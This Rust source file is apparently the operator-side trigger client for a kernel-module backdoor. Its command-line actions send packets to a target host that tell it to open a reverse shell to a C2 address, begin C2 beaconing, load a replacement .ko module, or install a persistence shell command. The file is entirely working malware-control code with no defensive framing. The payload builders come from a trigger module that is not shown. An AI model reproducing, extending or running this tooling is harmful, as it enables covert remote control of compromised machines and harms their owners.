mod trigger;

use std::net::Ipv4Addr;
use std::process::exit;
use std::str::FromStr;

use trigger::{
    beacon_payload, revshell_payload, send_trigger, ActionKind, DEFAULT_BEACON_INTERVAL,
    DEFAULT_PORT,
};

fn decode_hex(s: &str) -> Result<Vec<u8>, String> {
    let b = s.as_bytes();
    if b.len() % 2 != 0 {
        return Err("hex payload must have even length".into());
    }
    let mut out = Vec::with_capacity(b.len() / 2);
    let mut i = 0;
    while i < b.len() {
        let hi = (b[i] as char).to_digit(16).ok_or("bad hex digit")?;
        let lo = (b[i + 1] as char).to_digit(16).ok_or("bad hex digit")?;
        out.push(((hi << 4) | lo) as u8);
        i += 2;
    }
    Ok(out)
}

fn parse_c2(s: &str) -> Result<(Ipv4Addr, u16), String> {
    let (ip, port) = match s.split_once(':') {
        Some((ip, p)) => {
            let port: u16 = p.parse().map_err(|_| format!("bad port: {p}"))?;
            (ip, port)
        }
        None => (s, DEFAULT_PORT),
    };
    let ip = Ipv4Addr::from_str(ip).map_err(|_| format!("bad ip: {ip}"))?;
    Ok((ip, port))
}

fn usage(prog: &str) {
    eprintln!("usage: {prog} <dst_ip> <action> [arg]");
    eprintln!("  revshell [c2_ip[:port]]");
    eprintln!("  beacon   [c2_ip[:port]] [interval_sec]");
    eprintln!("  update   <path.ko>");
    eprintln!("  persist  <shell command>");
    eprintln!("  test     [hex payload]");
}

fn run() -> Result<(), String> {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 3 {
        usage(&args[0]);
        return Err("missing arguments".into());
    }

    let dst = Ipv4Addr::from_str(&args[1]).map_err(|_| "bad destination ip")?;

    let (action, payload) = match args[2].as_str() {
        "revshell" => {
            let c2 = args.get(3).map(String::as_str).unwrap_or("127.0.0.1");
            let (ip, port) = parse_c2(c2)?;
            (ActionKind::RevShell, revshell_payload(ip, port))
        }
        "beacon" => {
            let c2 = args.get(3).map(String::as_str).unwrap_or("127.0.0.1");
            let (ip, port) = parse_c2(c2)?;
            let interval = match args.get(4) {
                Some(v) => {
                    let n: u16 = v.parse().map_err(|_| format!("bad interval: {v}"))?;
                    if n == 0 {
                        return Err("interval must be > 0".into());
                    }
                    n
                }
                None => DEFAULT_BEACON_INTERVAL,
            };
            (ActionKind::BeaconStart, beacon_payload(ip, port, interval))
        }
        "update" => {
            let path = args.get(3).ok_or("update requires path to .ko")?;
            if path.is_empty() || path.len() > 200 {
                return Err("bad module path".into());
            }
            (ActionKind::UpdateLkm, path.as_bytes().to_vec())
        }
        "persist" => {
            let cmd = args[3..].join(" ");
            if cmd.is_empty() {
                return Err("persist requires a shell command".into());
            }
            (ActionKind::Persistence, cmd.into_bytes())
        }
        "test" => {
            let payload = match args.get(3) {
                Some(hex) => decode_hex(hex)?,
                None => Vec::new(),
            };
            (ActionKind::Test, payload)
        }
        other => return Err(format!("unknown action: {other}")),
    };

    send_trigger(dst, action, &payload).map_err(|e| format!("send failed: {e}"))
}

fn main() {
    if let Err(e) = run() {
        eprintln!("error: {e}");
        exit(1);
    }
}
